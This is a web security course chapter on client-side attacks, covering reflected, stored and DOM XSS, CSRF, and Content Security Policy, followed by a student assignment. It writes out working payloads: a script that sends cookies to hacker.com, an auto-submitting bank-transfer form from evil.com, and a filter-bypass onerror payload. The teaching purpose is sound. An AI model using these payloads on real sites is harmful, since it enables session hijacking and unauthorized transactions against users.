# Volume 2: Web Security Architecture
## Chapter 3: Client-Side Security

**"The browser is the battlefield."**

### 1. Introduction
The server handles the data, but the browser handles the user. Attacks here target the *user's session*, not the database directly.

### 2. Cross-Site Scripting (XSS)
Injecting malicious JavaScript into a page viewed by other users.

#### 2.1 Reflected XSS
*   **Mechanism:** The payload is in the URL.
    *   `http://site.com/search?q=<script>alert('Please Login Again')</script>`
*   **Attack:** You send this link to a victim. They click it. The script runs.

#### 2.2 Stored XSS (Persistent)
*   **Mechanism:** The payload is saved in the Database.
    *   You post a comment: `Nice post! <script>fetch('http://hacker.com?cookie='+document.cookie)</script>`
*   **Attack:** Any admin who views the comment section gets their cookies stolen instantly.

#### 2.3 DOM XSS
*   **Mechanism:** purely client-side code flaw.
    *   `div.innerHTML = location.hash`
*   **Attack:** `site.com#<img src=x onerror=alert(1)>`

### 3. Cross-Site Request Forgery (CSRF)
Tricking a user's browser into performing an action they didn't intend.
*   **Scenario:** You are logged into your bank. You visit `evil.com`.
*   **Attack:** `evil.com` has a hidden form:
    ```html
    <form action="https://bank.com/transfer" method="POST">
      <input type="hidden" name="to" value="Hacker">
      <input type="submit">
    </form>
    <script>document.forms[0].submit()</script>
    ```
*   **Result:** Your browser sends the POST request to the bank. Since you are logged in, the bank accepts it (Cookies are sent automatically!).
*   **Defense:** **CSRF Tokens.** A random secret value in the form that `evil.com` cannot guess.

### 4. Content Security Policy (CSP)
The ultimate defense against XSS.
*   **Concept:** A whitelist of where scripts can load from.
*   **Header:** `Content-Security-Policy: default-src 'self'; script-src https://trusted.cdn.com`
*   **Result:** Even if an attacker injects `<script>evil()</script>`, the browser refuses to run it because it's inline (not from the CDN).

---

### 5. Assignment: The XSS Hunter
**Scenario:** You have a customized HTML file.

**Task:**
1.  **Create a Proof of Concept (PoC):**
    *   Create a file `test.html`.
    *   Add a script that steals cookies: `alert(document.cookie)`.
2.  **Defense Check:**
    *   Why doesn't this work on Facebook?
    *   Look for the `HttpOnly` cookie flag (covered in Chapter 1). If a cookie is HttpOnly, `document.cookie` returns nothing.
3.  **Bypass:**
    *   If a site blocks the word `<script>`, try `<img src=x onerror=alert(1)>`. Does it work?
